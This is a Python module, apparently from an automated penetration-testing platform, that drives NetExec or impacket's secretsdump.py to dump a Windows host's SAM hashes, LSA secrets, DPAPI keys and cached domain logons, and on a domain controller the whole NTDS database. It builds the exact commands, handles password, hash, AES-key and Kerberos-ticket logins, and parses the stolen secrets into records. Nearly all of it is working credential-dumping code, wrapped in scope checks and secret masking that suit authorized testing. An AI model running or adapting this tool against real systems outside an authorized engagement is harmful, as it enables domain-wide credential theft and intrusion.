"""Dump the SAM and LSA secrets of a Windows host (The Hacker Recipes
ad/movement/credentials/dumping/sam-and-lsa-secrets) with a login that is administrator there: the
local accounts' hashes (the machine account's among them), the LSA secrets (the DPAPI system keys,
NL$KM, service-account and autologon passwords) and the cached domain logons (DCC2). MITRE ATT&CK
T1003.002 (Security Account Manager) and T1003.004 (LSA Secrets) over the network.
action_class is intrusive.

Two backends, the two routes the recipe lists:

  nxc (the default)  nxc smb <host> -u <login> <secret> [-d <domain> | --local-auth]
                     --sam <method> --lsa <method>
                     One run for everything. `method` is each dump's: regdump reads the hives
                     through the remote registry (it starts that service on the host); secdump saves
                     them to ADMIN$ and reads the files back. --lsa also dumps the cached logons.
  impacket           secretsdump.py [domain/]login[:secret]@<target> -target-ip <host>
                     [-hashes :NT | -aesKey KEY]
                     SAM, LSA secrets and cached logons. On a domain controller it ALSO dumps
                     NTDS.DIT (DRSUAPI), and there is no switch to turn that off: the tool has
                     -skip-sam and -skip-security only. It saves the hives to the host's
                     %SYSTEMROOT%\\Temp, reads them over SMB and removes them afterwards. A local
                     account is not offered here: with no domain, the tool authenticates with an
                     empty one. For a local account use the nxc backend, which takes the host's own
                     name as the domain (--local-auth).

HYGIENE: everything the dump yields is a SECRET. parse_output RETURNS the records (the depot's own
loot_parsers.Parsed fields) for the runner to hand to the core; nothing is logged here, and
build_argv(mask=True) stars the login. NetExec also exports the dumps under its state directory and
keeps every hash in its workspace database: the runner points both at the job's workspace, which is
shredded when the job ends. The login the job came with is left out of the records: NetExec echoes
it on its login line, and it is not something the dump found.

INTERFACES VERIFIED in the runner image (impacket 0.13.1, NetExec 1.5.1):
  `nxc smb --help`, protocols/smb/proto_args.py:35-36: --sam and --lsa, each choices
    {regdump,secdump}, nargs="?", const="regdump". -p / -H / --aesKey carry the secret; -d and
    --local-auth go one with the other. protocols/smb.py sam() and lsa(): regdump reads the hives
    with pypykatz's registry reader, secdump with impacket's SAMHashes / LSASecrets; lsa() calls
    dumpCachedHashes() and dumpSecrets() and exports <file>.cached and <file>.secrets under
    NXC_PATH/logs/lsa/.
  `secretsdump.py --help`: the positional target is "[[domain/]username[:password]@]<targetName or
    address>"; -target-ip; -hashes LMHASH:NTHASH; -aesKey. Its library (impacket/examples/
    secretsdump.py) prints "[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)", "[*] Dumping LSA
    Secrets" and "[*] Dumping cached domain logon information (domain/username:hash)" ahead of the
    records, all on stdout through impacket's logger; RemoteOperations starts the RemoteRegistry
    service and saves each hive with hBaseRegSaveKey into ..\\Temp (line 980).
The lines are read by the depot's own parsers (loot_parsers.parse_secretsdump, parse_netexec),
which already handle these shapes for output an operator imports.
"""

from __future__ import annotations

import ipaddress
import re
from dataclasses import asdict
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..loot_parsers import parse
from ..policy.scope import ActionClass
from . import tickets
from .logins import sam

ACTION_CLASS = ActionClass.intrusive  # dumping the SAM and the LSA is a credential attack

IMPACKET_PY = "/opt/impacket/bin/python"
IMPACKET_BIN = "/opt/impacket/bin"
TOOL = "secretsdump.py"
MAX_ROWS = 20000
STARS = "********"

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"  # the empty-LM placeholder impacket and nxc expect
_ANSI = re.compile(r"\x1b\[[0-9;]*m")
# A line NetExec prefixed with its four columns (nxc/logger.py): protocol, host, port, hostname.
# The dumps themselves print without the prefix, through their own logger.
_NXC_LINE = re.compile(r"^\S+\s+\S+\s+\d+\s+\S+\s+(?P<msg>.+?)\s*$")
# A tool's own error line: impacket's "[-] ...", or the same after NetExec's four columns.
_ERROR = re.compile(r"^(?:\S+\s+\S+\s+\d+\s+\S+\s+)?\[\-\]\s*(?P<msg>.+?)\s*$", re.M)


class Backend(str, Enum):
    nxc = "nxc"          # NetExec: --sam --lsa. The default.
    impacket = "impacket"  # impacket's secretsdump.py


class Method(str, Enum):
    regdump = "regdump"  # nxc: read the hives through the remote registry. The default.
    secdump = "secdump"  # nxc: save them to ADMIN$ and read the files


class SecretsDumpRequest(BaseModel):
    """A runnable dump: the host, a login with administrator rights on it, exactly one secret, the
    backend and (for nxc) each dump's method. Everything the dump yields is produced by the runner
    and never rides this model."""

    model_config = ConfigDict(extra="forbid")

    host: str                 # the machine whose SAM and LSA are dumped: the plan's policy target. An IP.
    username: str
    domain: str | None = None  # omitted (with local_auth) for a local account
    local_auth: bool = False   # authenticate to the host's own SAM, not the domain
    backend: Backend = Backend.nxc
    method: Method = Method.regdump  # the nxc backend only
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    # A Kerberos ticket is the fourth login, with the impacket backend. A ticket, and an AES key,
    # log in through the KDC and name the host as the ticket does; the runner resolves no name, so
    # both take the domain controller's address and the host's DNS name (tools/tickets.py).
    use_ccache: bool = False
    ccache_b64: str | None = None
    dc_ip: str | None = None
    hostname: str | None = None

    @field_validator("host")
    @classmethod
    def _host(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            raise ValueError("host must be an IP address so egress can be checked")
        return value

    @field_validator("ccache_b64")
    @classmethod
    def _ccache(cls, value: str | None) -> str | None:
        if value is not None:
            tickets.ccache_bytes(value)
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str | None) -> str | None:
        if value is None:
            return None
        try:
            return str(ipaddress.ip_address(value.strip()))
        except ValueError:
            raise ValueError("dc_ip: the domain controller's IP address (the runner resolves no name)") from None

    @field_validator("hostname")
    @classmethod
    def _hostname(cls, value: str | None) -> str | None:
        return None if value is None else tickets.check_fqdn(value)

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not value:
            return None
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    def kerberos(self) -> bool:
        """A login that goes through the KDC: a ticket, or an AES key."""
        return self.use_ccache or (self.aes_key is not None and self.backend is Backend.impacket)

    @model_validator(mode="after")
    def _coherent(self) -> SecretsDumpRequest:
        secrets = sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                       self.use_ccache])
        if secrets != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key (a login with administrator rights on "
                             "the host), or use_ccache (a Kerberos ticket)")
        if self.use_ccache != (self.ccache_b64 is not None):
            raise ValueError("use_ccache and ccache_b64 go together: the ticket is the login")
        if self.use_ccache and self.backend is not Backend.impacket:
            raise ValueError("a Kerberos ticket logs in with backend=impacket")
        if self.kerberos():
            # secretsdump.py takes -k -no-pass, and finds the KDC and the host's name by address
            # and by name; NetExec (the nxc backend) would want the target as its DNS name.
            if self.dc_ip is None:
                raise ValueError(f"a {self._login()} login needs dc_ip: the domain controller's address (the runner resolves no name)")
            if self.hostname is None:
                raise ValueError(f"a {self._login()} login needs hostname: the host's DNS name, which the ticket names")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.local_auth == (self.domain is not None):
            raise ValueError("give either domain or local_auth, not both")
        if self.local_auth and self.backend is Backend.impacket:
            raise ValueError(
                "the impacket backend needs a domain: for a local account use backend=nxc with local_auth")
        return self

    def _login(self) -> str:
        return "Kerberos ticket" if self.use_ccache else "Kerberos (AES key)"

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _target(self, mask: bool) -> str:
        """secretsdump.py's positional: domain/login[:secret]@host. A Kerberos login names the host
        as the ticket does, by its DNS name; -target-ip carries the address."""
        login = f"{self.domain}/{sam(self.username)}"
        if self.password is not None:
            return f"{login}:{STARS if mask else self.password}@{self.host}"
        if self.kerberos():
            return f"{login}@{self.hostname}"
        return f"{login}@{self.host}"

    def login_secrets(self) -> set[str]:
        """The secret values the job itself logs in with, lower-cased."""
        return {value.lower() for value in (self.password, self.nt_hash, self.aes_key) if value}


class SecretsDumpSpec(BaseModel):
    """The persistable part: everything but the secret. The plan stores this and names one depot
    item, a login (credential_id) or a Kerberos ticket (ticket_id); the engine reveals it at run
    time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    host: str
    username: str
    credential_id: str | None = None
    ticket_id: str | None = None  # a depot item of kind ticket: the Kerberos credential cache
    domain: str | None = None
    local_auth: bool = False
    backend: Backend = Backend.nxc
    method: Method = Method.regdump
    dc_ip: str | None = None
    hostname: str | None = None

    _host = field_validator("host")(SecretsDumpRequest._host.__func__)
    _domain = field_validator("domain")(SecretsDumpRequest._domain.__func__)
    _username = field_validator("username")(SecretsDumpRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(SecretsDumpRequest._dc_ip.__func__)
    _hostname = field_validator("hostname")(SecretsDumpRequest._hostname.__func__)

    @field_validator("credential_id", "ticket_id")
    @classmethod
    def _loot_id(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not re.fullmatch(r"[A-Za-z0-9_-]{1,64}", value):
            raise ValueError("credential_id and ticket_id are depot loot ids")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> SecretsDumpSpec:
        if (self.credential_id is not None) == (self.ticket_id is not None):
            raise ValueError("name exactly one login: credential_id (a password, NT hash or AES key) or ticket_id (a Kerberos ticket)")
        if self.ticket_id is not None:
            if self.backend is not Backend.impacket:
                raise ValueError("a Kerberos ticket logs in with backend=impacket")
            if self.dc_ip is None or self.hostname is None:
                raise ValueError("a Kerberos ticket needs dc_ip (the domain controller's address) and hostname (the host's DNS name)")
        if self.local_auth == (self.domain is not None):
            raise ValueError("give either domain or local_auth, not both")
        if self.local_auth and self.backend is Backend.impacket:
            raise ValueError(
                "the impacket backend needs a domain: for a local account use backend=nxc with local_auth")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> SecretsDumpRequest:
        if self.ticket_id is not None:
            secret = {"use_ccache": True, **secret}  # the engine revealed ccache_b64
        return SecretsDumpRequest(
            host=self.host, username=self.username, domain=self.domain, local_auth=self.local_auth,
            backend=self.backend, method=self.method, dc_ip=self.dc_ip, hostname=self.hostname, **secret,
        )


def build_argv(req: SecretsDumpRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for the dump, on the backend chosen. The runner passes it to exec
    (no shell). mask=True stars the login secret."""
    if req.backend is Backend.nxc:
        argv = ["nxc", "smb", req.host, "-u", sam(req.username)]
        if req.password is not None:
            argv += ["-p", STARS if mask else req.password]
        elif req.nt_hash is not None:
            argv += ["-H", STARS if mask else req._hashes()]
        else:
            argv += ["--aesKey", STARS if mask else req.aes_key]
        argv += ["--local-auth"] if req.local_auth else ["-d", req.domain]
        argv += ["--sam", req.method.value, "--lsa", req.method.value]
    else:
        argv = [IMPACKET_PY, f"{IMPACKET_BIN}/{TOOL}", "-target-ip", req.host]
        if req.nt_hash is not None:
            argv += ["-hashes", STARS if mask else req._hashes()]
        elif req.aes_key is not None:
            # An AES key is a Kerberos login for secretsdump.py too (-k -no-pass, then the KDC by
            # address). Without -k the tool would try NTLM with an empty hash.
            argv += ["-aesKey", STARS if mask else req.aes_key, "-k", "-no-pass"]
        elif req.use_ccache:
            argv += ["-k", "-no-pass"]
        if req.kerberos():
            argv += ["-dc-ip", req.dc_ip or ""]
        argv.append(req._target(mask))  # a password has no flag: it rides the positional

    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, STARS,
              req._target(mask=True), req._target(mask=False), sam(req.username), req.domain}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: SecretsDumpRequest) -> str:
    """The command line for the operator, with the login masked."""
    return " ".join(build_argv(req, mask=True))


_MISLEADING = "Policy SPN target name validation might be restricting full DRSUAPI dump"


def _said(req: SecretsDumpRequest, errors: list, joined: str, records: list) -> list:
    """The tool's error lines, in words that are true. With -k -no-pass and a cache file present
    (even an empty one) secretsdump.py prints one line for EVERY failure of a ticket login -- an
    unusable ticket, a domain controller not answering on port 88, a host that is not there -- and
    exits 0 (observed in the runner image, 2026-12-09). The line blames a policy that is probably
    not there; a ticket login that recovered nothing is reported as what is known: it did not get
    in, and the three things to check."""
    listed = joined.splitlines()[:20] if errors else []
    if req.use_ccache and not records and any(_MISLEADING in line for line in listed):
        listed = [line if _MISLEADING not in line else (
            "the Kerberos ticket did not get this login in (secretsdump.py prints only that line for any failure "
            "of a ticket login: an unusable ticket, a domain controller not answering on port 88, or a host that "
            f"is not there -- check the ticket, dc_ip {req.dc_ip} and the host's DNS name {req.hostname})")
            for line in listed]
    return listed


def parse_output(stdout: str, req: SecretsDumpRequest) -> dict:
    """What the dump yielded, and whether it worked.

    records   the secrets, as depot records (loot_parsers.Parsed fields): an NT or LM hash per
              local account with its RID, the cached logons as DCC2 hashes, the DPAPI system keys
              and NL$KM, LSA secrets as passwords, and -- on a domain controller, with the impacket
              backend -- every NT hash and Kerberos key in the domain. The job's own login is not
              among them. All of this is SECRET: it goes to the core for the depot and nowhere else.
    counts    how many, per kind and type ("hash/nt", "hash/dcc2", "key/dpapi", "password").
    accounts  the account names, for the plan and the log.
    sections  which dumps ran: sam, lsa, cached, ntds.
    errors    the tool's own error lines ([-] ...), with the login starred out.
    """
    lines = _ANSI.sub("", stdout).splitlines()
    # Each parser reads the lines it was written for. The secretsdump one reads what the dumps
    # print; the NetExec one strips the four columns NetExec puts in front of its own lines. Given
    # NetExec's lines too, the secretsdump parser read "SMB host port name dpapi_machinekey:0x..."
    # as an LSA secret and produced a password record with the columns for an account name.
    prefixed = [line for line in lines if _NXC_LINE.match(line)]
    ours = req.login_secrets()
    found: dict[tuple, dict] = {}
    for parser, text in (("secretsdump", "\n".join(line for line in lines if line not in prefixed)),
                         ("netexec", "\n".join(prefixed))):
        if not text.strip():
            continue
        for item in parse(parser, text)[1]:
            if item.value.lower() in ours:
                continue  # the login the job came with: NetExec prints it back on its login line
            value = item.value.lower() if item.kind in ("hash", "key") else item.value
            key = (item.kind, item.hash_type, value, item.account.lower(), item.realm.lower())
            found.setdefault(key, asdict(item))
    kept = list(found.values())
    records = kept[:MAX_ROWS]

    counts: dict[str, int] = {}
    for record in records:
        label = "/".join(part for part in (record["kind"], record.get("hash_type", "")) if part)
        counts[label] = counts.get(label, 0) + 1
    flat = "\n".join(lines)
    errors = _ERROR.findall(flat)
    joined = "\n".join(errors)
    for secret in (req.password, req.nt_hash, req.aes_key):
        if secret:
            joined = joined.replace(secret, STARS).replace(secret.lower(), STARS).replace(secret.upper(), STARS)
    return {
        "backend": req.backend.value, "method": req.method.value if req.backend is Backend.nxc else "",
        "host": req.host, "records": records, "counts": counts,
        "accounts": sorted({r["account"] for r in records if r.get("account")}),
        "sections": [name for name, header in (("sam", "Dumping local SAM hashes"),
                                               ("lsa", "Dumping LSA Secrets"),
                                               ("cached", "cached domain logon"),
                                               ("ntds", "Dumping NTDS database")) if header in flat],
        "errors": _said(req, errors, joined, records),
        # how many records were beyond the cap (a large domain's NTDS dump): said, never dropped
        # in silence
        "truncated": len(kept) - len(records),
    }
